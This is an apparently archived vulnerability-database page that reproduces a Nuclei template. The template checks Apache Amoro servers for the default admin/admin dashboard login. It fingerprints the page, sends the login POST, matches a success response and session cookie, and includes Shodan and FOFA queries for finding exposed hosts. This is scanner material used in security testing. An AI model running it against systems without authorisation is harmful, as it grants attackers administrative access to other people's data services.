---
title: 'apache-amoro-default-login: Apache Amoro - Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: amoro
published: '2026-11-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-amoro-default-login.yaml
biupoc_url: https://poc.biu.life/ti/LIVt5XA2wdTwIvpNqz33GVizsLFILSzIcbi2boxjSCfrn4yctoL6PFxCiqyVSkFhGGGXO7q0C_ZcoeHgBWwcqRBQzfE
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-amoro-default-login.yaml
---

# apache-amoro-default-login: Apache Amoro - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LIVt5XA2wdTwIvpNqz33GVizsLFILSzIcbi2boxjSCfrn4yctoL6PFxCiqyVSkFhGGGXO7q0C_ZcoeHgBWwcqRBQzfE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：amoro
- **收录日期**：2026-11-16
- **PoC 状态**：Public

## 描述

Apache Amoro ships with the dashboard administrator credentials admin/admin in the default AMS configuration, and the default login provider accepts them until ams.admin-password is changed. An attacker who logs in with these credentials gains administrative access to the Amoro Management Service, including catalogs, optimizer groups, table maintenance and the SQL terminal.

## PoC

```yaml
id: apache-amoro-default-login

info:
  name: Apache Amoro - Default Login
  author: s4e-io
  severity: high
  description: |
    Apache Amoro ships with the dashboard administrator credentials admin/admin in the default AMS configuration, and the default login provider accepts them until ams.admin-password is changed. An attacker who logs in with these credentials gains administrative access to the Amoro Management Service, including catalogs, optimizer groups, table maintenance and the SQL terminal.
  reference:
    - https://amoro.apache.org/quick-start/
    - https://github.com/apache/amoro/blob/v0.9.0-incubating/dist/src/main/amoro-bin/conf/config.yaml
    - https://github.com/apache/amoro/blob/v0.9.0-incubating/amoro-ams/src/main/java/org/apache/amoro/server/dashboard/controller/LoginController.java
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    vendor: apache
    product: amoro
    shodan-query: http.title:"Apache Amoro"
    fofa-query: title="Apache Amoro"
  tags: amoro,apache,default-login,vuln

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    host-redirects: true
    max-redirects: 2

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "<title>Apache Amoro")'
        condition: and
        internal: true

  - raw:
      - |
        POST /api/ams/v1/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"user":"{{username}}","password":"{{password}}"}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"code\":200", "\"message\":\"success\"")'
          - 'contains(header, "JSESSIONID=")'
        condition: and

    extractors:
      - type: dsl
        dsl:
          - username + ":" + password
# digest: 490a0046304402204fee5aef02b987ca181778f40502c37313dca3c01c652ba7d8f7b88d43b4509f02201eb349c10e3b55db49a35e2eed2cfa55a7cde2fbb1d30ac72bc9f1c76ce30123:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_apache-amoro-default-login-apache-amoro-default-login.yaml`](../../pocs/2026/2026_apache-amoro-default-login-apache-amoro-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-amoro-default-login.yaml
